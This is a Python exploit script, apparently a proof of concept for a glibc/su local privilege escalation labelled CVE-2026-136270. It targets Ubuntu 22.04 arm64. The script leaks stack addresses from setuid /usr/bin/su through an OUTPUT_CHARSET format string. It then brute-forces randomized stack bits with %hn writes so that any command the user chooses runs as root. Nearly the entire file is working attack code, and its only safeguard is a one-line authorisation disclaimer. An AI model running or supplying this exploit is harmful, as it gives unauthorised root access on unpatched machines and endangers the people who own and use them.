#!/usr/bin/env python3
"""
One-click CVE-2026-136270 / GLIBC-SA-2026-0033 ("glibchit") root proof.

Run as a normal unprivileged user on the calibrated target:

    python3 ./oneclick.py

By default it runs `id; test -r /etc/shadow && echo SHADOW_READABLE` as root
and prints the output in a ROOT PROOF banner.  A custom command can be passed:

    python3 ./oneclick.py -c 'id; whoami'

The script is self-contained: it verifies the vulnerable `su` leak/layout,
brute-forces the 12 randomized stack bits with parallel `su` executions, and
only prints the proof banner after its uid-0 marker is observed.

Target calibrated here:
  * Ubuntu 22.04 (jammy), aarch64
  * glibc 2.35-0ubuntu3.15 (vulnerable; fixed in 2.35-0ubuntu3.19+)
  * util-linux su 2.37.2-4ubuntu3.6
  * /usr/bin/su sha256:
      ff137a28462dcb543ba5ab1c11bad8dc573eee58eca65fd56412e988c22ddd89
  * German util-linux translation catalog from language-pack-de

Only use this against systems you own or are explicitly authorized to test.
"""

from __future__ import annotations

import argparse
import hashlib
import os
import random
import re
import resource
import select
import selectors
import stat
import subprocess
import sys
import time

# ---------------------------------------------------------------------------
# Target-specific constants (Ubuntu 22.04 arm64 calibration)
# ---------------------------------------------------------------------------

TARGET = "/usr/bin/su"
REFERENCE_SU_SHA256 = (
    "ff137a28462dcb543ba5ab1c11bad8dc573eee58eca65fd56412e988c22ddd89"
)
CATALOG_PATHS = (
    "/usr/share/locale-langpack/de/LC_MESSAGES/util-linux.mo",
    "/usr/share/locale/de/LC_MESSAGES/util-linux.mo",
)

DEFAULT_COMMAND = "id; test -r /etc/shadow && echo SHADOW_READABLE"

CHARSET_LEN = 9007
FORMAT_OFFSET = 4572
BASE_COUNT = 76
PREFIX = b"UTF-7//"
BITFIELD_OFFSET = 0x390
BITFIELD_WRITE = 0x0011
SLOT40_INITIAL_OFFSET = 0x420
SLOT40_OFFSET = 0x100
ARG26_OFFSET = 0x0D0
MASK64 = (1 << 64) - 1
MAX_OUTPUT = 1 << 20

PROBE_FORMAT = b"PROBE:%26$p:%34$p:%40$p:END"
PROBE_RE = re.compile(
    rb"PROBE:(0x[0-9a-f]+):(0x[0-9a-f]+):(0x[0-9a-f]+):END"
)
ROOT_UID_MARKER = b"__ROOT_UID__:0\n"

PREFIX_FILLER = PREFIX + b"A" * (FORMAT_OFFSET - len(PREFIX))
TAIL_LEN = CHARSET_LEN - FORMAT_OFFSET

# Guesses straddling a 64 KiB boundary cannot be retargeted with one %hn.
VALID_GUESSES = [
    g
    for g in range(0, 0x10000, 16)
    if ((g + SLOT40_INITIAL_OFFSET) >> 16) == ((g + BITFIELD_OFFSET) >> 16)
]


# ---------------------------------------------------------------------------
# Payload builders
# ---------------------------------------------------------------------------


def build_exploit_format(sp_low16: int) -> bytes:
    """Two-write self-modifying format string for a guessed SP low16."""
    target_low16 = (sp_low16 + BITFIELD_OFFSET) & 0xFFFF

    count = (BASE_COUNT + 32) & 0xFFFF
    w1 = (target_low16 - count) & 0xFFFF
    if w1 == 0:
        w1 = 0x10000
    fmt = b"%c" * 32 + b"%%%dc%%hn" % w1
    count = (count + w1) & 0xFFFF
    assert count == target_low16

    count = (count + 4) & 0xFFFF
    w2 = (BITFIELD_WRITE - count) & 0xFFFF
    if w2 == 0:
        w2 = 0x10000
    fmt += b"%c" * 4 + b"%%%dc%%hn" % w2
    assert (count + w2) & 0xFFFF == BITFIELD_WRITE
    return fmt


def make_charset(fmt: bytes) -> bytes:
    if len(fmt) > TAIL_LEN:
        raise ValueError("format string too long")
    if any(ch in fmt for ch in (b"/", b",", b"\x00")):
        raise ValueError("format string contains /, comma, or NUL")
    return PREFIX_FILLER + fmt + b"A" * (TAIL_LEN - len(fmt))


def charset_for_guess(sp_low16: int) -> bytes:
    return make_charset(build_exploit_format(sp_low16))


# ---------------------------------------------------------------------------
# Preflight probe
# ---------------------------------------------------------------------------


def _read_until(fd: int, marker: bytes, timeout: float) -> bytes:
    data = bytearray()
    deadline = time.monotonic() + timeout
    while marker not in data and len(data) < MAX_OUTPUT:
        remaining = deadline - time.monotonic()
        if remaining <= 0:
            break
        try:
            ready, _, _ = select.select([fd], [], [], remaining)
        except (OSError, ValueError):
            break
        if not ready:
            break
        try:
            chunk = os.read(fd, 65536)
        except OSError:
            break
        if not chunk:
            break
        data += chunk
    return bytes(data)


def sha256_file(path: str) -> str | None:
    try:
        h = hashlib.sha256()
        with open(path, "rb") as f:
            for chunk in iter(lambda: f.read(65536), b""):
                h.update(chunk)
        return h.hexdigest()
    except OSError:
        return None


def probe_target(target: str) -> tuple[dict | None, bytes]:
    """Benign positional leak probe; no writes are performed."""
    env = {
        b"LANGUAGE": b"de",
        b"LANG": b"C.UTF-8",
        b"OUTPUT_CHARSET": make_charset(PROBE_FORMAT),
    }
    argv = [os.fsencode(target), b"-l", b"-p", b"-c", b"/bin/true"]
    proc = subprocess.Popen(
        argv,
        env=env,
        stdin=subprocess.DEVNULL,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.PIPE,
    )
    try:
        data = _read_until(proc.stderr.fileno(), b":END", 1.5)
    finally:
        try:
            proc.kill()
        except OSError:
            pass
        try:
            proc.wait(timeout=1.0)
        except subprocess.TimeoutExpired:
            try:
                proc.kill()
                proc.wait(timeout=1.0)
            except Exception:
                pass
        try:
            proc.stderr.close()
        except OSError:
            pass

    match = PROBE_RE.search(data)
    if not match:
        return None, data
    a26, a34, a40 = (int(x, 16) for x in match.groups())
    sp = (a34 - SLOT40_OFFSET) & MASK64
    layout = {
        "a26": a26,
        "a34": a34,
        "a40": a40,
        "sp": sp,
        "off26": (a26 - sp) & MASK64,
        "off34": (a34 - sp) & MASK64,
        "off40": (a40 - sp) & MASK64,
    }
    layout["ok"] = (
        layout["off26"] == ARG26_OFFSET
        and layout["off34"] == SLOT40_OFFSET
        and layout["off40"] == SLOT40_INITIAL_OFFSET
        and (sp & 0xF) == 0
    )
    return layout, data


# ---------------------------------------------------------------------------
# Brute-force engine (single-threaded, bounded in-flight su processes)
# ---------------------------------------------------------------------------


class Attempt:
    __slots__ = ("proc", "fd", "guess", "number", "started", "data")

    def __init__(
        self,
        proc: subprocess.Popen,
        fd: int,
        guess: int,
        number: int,
        started: float,
    ) -> None:
        self.proc = proc
        self.fd = fd
        self.guess = guess
        self.number = number
        self.started = started
        self.data = bytearray()


def run_bruteforce(
    target: str,
    command: bytes,
    workers: int,
    max_attempts: int,
    timeout: float,
    post_timeout: float = 1.0,
    progress_every: int = 2000,
) -> tuple[dict | None, dict, float, bool]:
    env_base = {b"LANGUAGE": b"de", b"LANG": b"C.UTF-8"}
    argv = [os.fsencode(target), b"-l", b"-p", b"-c", command]
    rng = random.Random(os.urandom(16))

    selector = selectors.DefaultSelector()
    active: dict[int, Attempt] = {}
    pending: list[subprocess.Popen] = []

    launched = 0
    completed = 0
    errors = 0
    winner: Attempt | None = None
    win_data: bytes | None = None
    win_guess: int | None = None
    win_number: int | None = None
    marker_latency: float | None = None
    winner_deadline: float | None = None
    interrupted = False
    start_time = time.monotonic()
    last_progress = 0

    def reap_pending() -> None:
        if not pending:
            return
        pending[:] = [proc for proc in pending if proc.poll() is None]

    def unregister(att: Attempt) -> None:
        try:
            selector.unregister(att.fd)
        except (KeyError, ValueError, OSError):
            pass

    def retire(att: Attempt, count_done: bool = True) -> None:
        nonlocal completed
        unregister(att)
        try:
            att.proc.kill()
        except OSError:
            pass
        try:
            att.proc.stdout.close()
        except OSError:
            pass
        active.pop(att.fd, None)
        pending.append(att.proc)
        if count_done:
            completed += 1

    def finish(att: Attempt, count_done: bool = True) -> None:
        nonlocal completed
        unregister(att)
        try:
            att.proc.stdout.close()
        except OSError:
            pass
        active.pop(att.fd, None)
        pending.append(att.proc)
        if count_done:
            completed += 1

    def launch() -> bool:
        nonlocal launched, errors
        if launched >= max_attempts:
            return False
        guess = VALID_GUESSES[rng.randrange(len(VALID_GUESSES))]
        env = dict(env_base)
        env[b"OUTPUT_CHARSET"] = charset_for_guess(guess)
        try:
            proc = subprocess.Popen(
                argv,
                env=env,
                stdin=subprocess.DEVNULL,
                stdout=subprocess.PIPE,
                stderr=subprocess.DEVNULL,
            )
        except OSError:
            errors += 1
            return False
        launched += 1
        started = time.monotonic()
        fd = proc.stdout.fileno()
        try:
            os.set_blocking(fd, False)
            att = Attempt(proc, fd, guess, launched, started)
            selector.register(fd, selectors.EVENT_READ, att)
        except Exception:
            try:
                proc.kill()
            except OSError:
                pass
            try:
                proc.stdout.close()
            except OSError:
                pass
            errors += 1
            return False
        active[fd] = att
        return True

    try:
        while True:
            launch_failed = False
            if winner is None and win_data is None:
                batch_start = time.monotonic()
                while len(active) < workers and launched < max_attempts:
                    if not launch():
                        launch_failed = True
                        break
                    if time.monotonic() - batch_start >= 0.02:
                        break
            if launch_failed and not active:
                if errors >= 100:
                    break
                time.sleep(0.002)

            if winner is None and launched >= max_attempts and not active:
                break

            now = time.monotonic()
            if winner is not None:
                deadlines = [winner_deadline]
            else:
                deadlines = [att.started + timeout for att in active.values()]
            need_more = (
                winner is None
                and win_data is None
                and len(active) < workers
                and launched < max_attempts
                and not launch_failed
            )
            if need_more:
                wait = 0.0
            elif deadlines:
                wait = min(0.02, max(0.0, min(deadlines) - now))
                if launch_failed and not active:
                    wait = min(wait, 0.002)
            else:
                wait = 0.0
            events = selector.select(wait)

            for key, _mask in events:
                att = key.data
                fd = key.fd
                if active.get(fd) is not att:
                    continue
                try:
                    chunk = os.read(fd, 65536)
                except BlockingIOError:
                    continue
                except OSError:
                    chunk = b""
                now = time.monotonic()
                if chunk:
                    room = MAX_OUTPUT - len(att.data)
                    if room > 0:
                        att.data += chunk[:room]
                    if (
                        winner is None
                        and win_data is None
                        and ROOT_UID_MARKER in att.data
                    ):
                        winner = att
                        win_guess = att.guess
                        win_number = att.number
                        marker_latency = now - att.started
                        winner_deadline = now + post_timeout
                        for other in list(active.values()):
                            if other is not att:
                                retire(other)
                    continue

                if att is winner:
                    win_data = bytes(att.data)
                    finish(att, count_done=False)
                    winner = None
                    break
                finish(att)

            if win_data is not None:
                break

            now = time.monotonic()
            if winner is not None:
                if winner_deadline is not None and now >= winner_deadline:
                    win_data = bytes(winner.data)
                    finish(winner, count_done=False)
                    winner = None
                    break
            else:
                expired = [
                    att
                    for att in active.values()
                    if now - att.started >= timeout
                ]
                for att in expired:
                    retire(att)

            reap_pending()

            if winner is None and launched >= max_attempts and not active:
                break

            if (
                progress_every
                and winner is None
                and win_data is None
                and completed >= last_progress + progress_every
            ):
                last_progress = (completed // progress_every) * progress_every
                elapsed = max(time.monotonic() - start_time, 1e-9)
                print(
                    f"[*] {completed} completed / {launched} launched in "
                    f"{elapsed:.1f}s ({completed / elapsed:.0f}/s)",
                    flush=True,
                )
    except KeyboardInterrupt:
        interrupted = True
        print("\n[!] Interrupted; cleaning up...", flush=True)
        if winner is not None and ROOT_UID_MARKER in winner.data:
            win_data = bytes(winner.data)
    finally:
        for att in list(active.values()):
            retire(att, count_done=False)
        try:
            selector.close()
        except OSError:
            pass
        cleanup_deadline = time.monotonic() + 1.0
        while pending and time.monotonic() < cleanup_deadline:
            reap_pending()
            if pending:
                time.sleep(0.005)

    elapsed = time.monotonic() - start_time
    stats = {
        "spawned": launched,
        "completed": completed,
        "errors": errors,
        "unreaped": len(pending),
    }
    result = None
    if win_data is not None and win_guess is not None and win_number is not None:
        result = {
            "data": win_data,
            "guess": win_guess,
            "attempt": win_number,
            "marker_latency": marker_latency or 0.0,
        }
    return result, stats, elapsed, interrupted


# ---------------------------------------------------------------------------
# CLI
# ---------------------------------------------------------------------------


def parse_args() -> argparse.Namespace:
    parser = argparse.ArgumentParser(
        description=(
            "One-click CVE-2026-136270 root proof (Ubuntu 22.04 arm64, "
            "glibc 2.35-0ubuntu3.15, su 2.37.2)"
        ),
        formatter_class=argparse.ArgumentDefaultsHelpFormatter,
    )
    parser.add_argument(
        "-c",
        "--command",
        default=DEFAULT_COMMAND,
        help="command to execute as root and display in the proof banner",
    )
    parser.add_argument(
        "--workers",
        type=int,
        default=0,
        help="max parallel su executions; 0 selects automatically (up to 96)",
    )
    parser.add_argument(
        "--attempts",
        type=int,
        default=40000,
        help="maximum total su executions before giving up",
    )
    parser.add_argument(
        "--timeout",
        type=float,
        default=0.2,
        help="per-attempt timeout in seconds",
    )
    return parser.parse_args()


def main() -> int:
    args = parse_args()
    if args.workers < 0:
        print("[!] --workers must be >= 0", file=sys.stderr)
        return 2
    if args.attempts < 1:
        print("[!] --attempts must be positive", file=sys.stderr)
        return 2
    if args.timeout <= 0:
        print("[!] --timeout must be positive", file=sys.stderr)
        return 2

    try:
        resource.setrlimit(resource.RLIMIT_CORE, (0, 0))
    except (ValueError, OSError):
        pass

    border = "=" * 66
    print(border)
    print(" CVE-2026-136270 / GLIBC-SA-2026-0033 (glibchit) one-click root proof")
    print(border, flush=True)

    # A proof must start unprivileged; otherwise root output proves nothing.
    if os.geteuid() == 0:
        print(
            "[!] Run this as a normal unprivileged user, not as root.",
            file=sys.stderr,
        )
        print(
            "    Starting as root would not prove privilege escalation.",
            file=sys.stderr,
        )
        return 2

    target = os.path.abspath(TARGET)
    if not os.path.isfile(target) or not os.access(target, os.X_OK):
        print(f"[!] Required setuid target not found: {target}", file=sys.stderr)
        return 2
    st = os.stat(target)
    if not (st.st_mode & stat.S_ISUID) or st.st_uid != 0:
        print(
            f"[!] {target} must be setuid root (mode 4755, owner root).",
            file=sys.stderr,
        )
        return 2

    digest = sha256_file(target)
    if digest != REFERENCE_SU_SHA256:
        print(
            f"[!] Note: {target} sha256={digest[:16] if digest else 'unknown'}... "
            "differs from the calibrated build.",
            flush=True,
        )
        print("    Continuing; the layout probe will decide compatibility.")
    else:
        print(f"[*] Target: {target} (sha256 {digest[:16]}...)")

    if not any(os.path.isfile(path) for path in CATALOG_PATHS):
        print(
            "[!] Missing German util-linux translation catalog.",
            file=sys.stderr,
        )
        print(
            "    Install it as root with: sudo apt-get update && "
            "sudo apt-get install -y language-pack-de",
            file=sys.stderr,
        )
        return 2

    print("[*] Checking the OUTPUT_CHARSET leak and stack layout...")
    layout, raw_probe = probe_target(target)
    if not layout or not layout["ok"]:
        print(
            "[!] Prerequisite check failed: vulnerable leak/layout not found.",
            file=sys.stderr,
        )
        if layout:
            print(
                "[!] Unexpected offsets: "
                f"arg26=SP+{layout['off26']:#x}, "
                f"arg34=SP+{layout['off34']:#x}, "
                f"arg40=SP+{layout['off40']:#x}",
                file=sys.stderr,
            )
        elif raw_probe:
            print(f"[!] stderr sample: {raw_probe[:200]!r}", file=sys.stderr)
        print(
            "    Required: unpatched glibc 2.35-0ubuntu3.15, the calibrated "
            "su 2.37.2 build, language-pack-de, and LANG=C.UTF-8 support.",
            file=sys.stderr,
        )
        return 2

    print(
        "[+] Preflight OK: leak confirmed at expected stack offsets "
        f"({layout['off26']:#x}, {layout['off34']:#x}, {layout['off40']:#x})."
    )

    workers = (
        args.workers
        if args.workers > 0
        else max(32, min(96, (os.cpu_count() or 4) * 24))
    )
    wrapped_command = (
        b"printf '__ROOT_UID__:%s\\n' \"$(/usr/bin/id -u)\"; "
        + args.command.encode("utf-8")
    )

    print(
        "[*] Running as an unprivileged user; waiting for root "
        f"(workers={workers}, max_attempts={args.attempts}, "
        f"timeout={args.timeout:.2f}s)..."
    )
    print(f"[*] Command to run as root: {args.command}", flush=True)

    result, stats, elapsed, interrupted = run_bruteforce(
        target=target,
        command=wrapped_command,
        workers=workers,
        max_attempts=args.attempts,
        timeout=args.timeout,
        post_timeout=1.0,
    )

    if result is not None:
        output = result["data"].replace(ROOT_UID_MARKER, b"", 1)
        text = output.decode("utf-8", "replace").strip("\n")
        print()
        print(border)
        print(" ROOT PROOF: command executed as uid 0")
        print(border)
        if text:
            print(text)
        else:
            print("(the command produced no output)")
        print(border)
        print(
            f"[+] Root obtained after {result['attempt']} attempts in "
            f"{elapsed:.2f}s (winning SP low16={result['guess']:#06x}, "
            f"marker latency={result['marker_latency'] * 1000:.1f} ms)"
        )
        return 0

    if interrupted:
        print("[-] Interrupted before root; child su processes were cleaned up.")
        return 130

    rate = stats["completed"] / elapsed if elapsed > 0 else 0.0
    print(
        f"[-] No root after {stats['spawned']} attempts in {elapsed:.1f}s "
        f"({rate:.0f}/s, errors={stats['errors']}, "
        f"unreaped={stats['unreaped']})"
    )
    print("    Retry the same command; the failure probability is ~0.006%.")
    return 1


if __name__ == "__main__":
    sys.exit(main())
